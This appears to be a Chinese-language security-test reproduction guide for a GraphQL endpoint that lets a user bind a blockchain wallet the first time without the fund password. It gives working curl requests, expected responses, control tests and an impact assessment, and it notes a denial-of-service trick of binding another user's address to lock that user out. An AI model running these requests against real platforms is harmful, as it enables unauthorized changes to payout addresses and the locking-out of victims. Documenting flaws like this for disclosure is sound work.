# SetUserBlockchainWallet 首绑钱包跳过资金密码二次验证

## 前置
- 任意普通用户 authorization token（无需管理员）
- 该账号 `User.blockchain_game_wallet` 为空（从未绑定过）
- **不需要知道资金密码**：即使账号已设置资金密码（has_set_balance_password=true），首绑分支也会被跳过

## 0. 打之前先判分支（这决定是否命中）
```bash
H='https://<TARGET>'; T='<普通用户 token>'
api(){ curl -sk --noproxy '*' -H 'content-type: application/json' -H "authorization: $T" \
  -X POST "$H/APIV2/GraphQL?l=zh-cn&pf=web&udid=qa" --data "$1"; }

api '{"query":"{ User { user_account blockchain_game_wallet has_set_balance_password } }"}'
# 期望：{"blockchain_game_wallet":"","has_set_balance_password":true}
#   → 钱包为空 = 走首绑分支；has_set_balance_password=true 用来证明「不是因为没有资金密码才放行」
```

## 1. 首绑（完全省略 balance_password）
```bash
api '{"query":"mutation { SetUserBlockchainWallet(input:{wallet:\"TMk084w2XXXXXXXXXXXXXXXXXXXXXXXX\"}) { message } }"}'
# 命中：200 {"data":{"SetUserBlockchainWallet":{"message":"设置成功"}}}
```

## 2. 回读确认真实落库（不能只看 message）
```bash
api '{"query":"{ User { blockchain_game_wallet has_set_balance_password } }"}'
# 期望：{"blockchain_game_wallet":"TMk08************************XXXXX", ...}
#   掩码前后段与提交地址一致 = 已写库，不是前端假成功
```

## 3. 阴性对照：必须证明「跳过的只是首绑分支」（否则只是普通业务功能）
```bash
# 同一账号第二次改址 + 错误资金密码
api '{"query":"mutation { SetUserBlockchainWallet(input:{wallet:\"TMk084w2YYYYYYYYYYYYYYYYYYYYYYYY\", balance_password:\"WrongPass-qa\"}) { message } }"}'
# 期望：200 {"errors":[{"message":"资金密码错误","error_code":10021}]}
# 无资金密码的账号第二次改址则为 10442
```
→ 第一次（空 → 地址）不校验、第二次（地址 → 地址）校验，缺陷定位在「首绑分支缺校验」。

## 4. 用第二个独立账号复现（防止单账号脏数据）
```bash
# 账号 B：钱包为空；传任意错误口令
api_B '{"query":"mutation { SetUserBlockchainWallet(input:{wallet:\"TMk084w2ZZZZZZZZZZZZZZZZZZZZZZZZ\", balance_password:\"WrongPass-qa\"}) { message } }"}'
# 同样 {"message":"设置成功"}，回读地址已落库
```
错误口径也被接受，说明首绑分支既没有「校验口令」也没有「口令必填」约束。

## 5. 影响边界（决定定级，必须实测再写报告）
```bash
api '{"query":"{ BlockchainGameList { game_id game_name recharge_wallet withdraw_wallet is_enabled } User { financial { has_bind_cryptocurrency user_cryptocurrency { id account } } } }"}'
```
本例返回 `BlockchainGameList: []`、`has_bind_cryptocurrency: false`、`user_cryptocurrency: []`：
该钱包只服务未开通的区块链 hash 彩票，不进入 USDT/法币/FPay 出账派生 → 当前不构成资金流劫持，
定级 medium（一旦该彩种开通即为结算地址劫持，风险升到 high/critical）。

## 6. 附带检查（同族接口对照 + 越权通道）
- `AddUserCryptocurrency(..., google_code:"000000")`：空码/错码均 10021 → 该兄弟接口无同类放行
- input 内塞 `user_id` / `user_account` → GraphQL 报 `Field ... is not defined by type SetUserBlockchainWalletInputObj`，无 IDOR 通道
- 用 A 账号绑 B 已绑地址 → `10633`「一组钱包仅可绑定一个用户」→ 先绑他人地址可把受害者锁死（可用作 DoS 面）

## 常见失败原因
- 账号钱包非空 → 直接走改址分支，必然要校验（换新注册账号）
- 用管理员 token 或错误鉴权头 → 401/权限错误，与本次缺陷无关
- 请求走系统代理 → 代理页造出假 200 或空 data，务必 `--noproxy '*'`
- 只看 `message` 不看回读 → 误判（必须回读掩码地址）